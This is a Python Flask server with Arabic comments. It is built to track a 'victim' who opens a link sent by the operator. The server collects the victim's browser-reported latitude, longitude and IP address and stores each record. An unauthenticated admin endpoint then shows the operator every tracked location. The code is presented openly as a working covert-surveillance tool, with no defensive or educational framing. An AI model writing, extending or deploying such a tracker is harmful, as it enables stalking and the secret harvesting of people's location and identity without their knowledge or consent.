from flask import Flask, render_template, request, jsonify
from flask_cors import CORS
import datetime
import uuid # لتوليد معرفات فريدة لكل تتبع

app = Flask(__name__)
CORS(app) # يتيح الاتصال بين الواجهة والسيرفر
tracking_data = []

# --- نقطة النهاية للاستقبال (التي يستدعيها الضحية عبر الرابط) ---
@app.route('/submit_location', methods=['POST'])
def submit_location():
    """
    يستقبل بيانات الموقع التي يرسلها المتصفح الخاص بالضحية.
    """
    try:
        data = request.json

        # 1. الحصول على IP من طلب الخادم
        client_ip = request.remote_addr 

        # 2. استخراج بيانات الموقع من الجافاسكريبت
        lat = data.get('latitude')
        lon = data.get('longitude')

        # 3. تخزين البيانات
        record = {
            'id': str(uuid.uuid4()), # معرف فريد لكل عملية تتبع
            'timestamp': datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            'client_ip': client_ip,
            'latitude': lat,
            'longitude': lon,
            'status': 'Tracked Successfully'
        }

        tracking_data.append(record)

        print(f"--- تم تسجيل تتبع جديد: {lat}, {lon} من IP: {client_ip}")

        return jsonify({"status": "success", "message": "تم تسجيل موقعك بنجاح"}), 200

    except Exception as e:
        print(f"Error in submission: {e}")
        return jsonify({"status": "error", "message": f"خطأ في التسجيل: {str(e)}"}), 500

# --- نقطة الوصول للمراقب (أنت) لرؤية النتائج ---
@app.route('/admin/view_data', methods=['GET'])
def view_data():
    """
    هذه هي لوحة التحكم الخاصة بك لمشاهدة كل التتبعات.
    """
    return jsonify(tracking_data), 200

# --- الصفحة الرئيسية (الرابط الذي ترسله للضحية) ---
@app.route('/')
def index():
    """
    هذه هي الصفحة التي سيفتحها الضحية.
    """
    return render_template('index.html')

if __name__ == '__main__':
    # تشغيل السيرفر على جميع المنافذ ليكون متاحاً للجميع
    app.run(host='0.0.0.0', port=5000, debug=True)
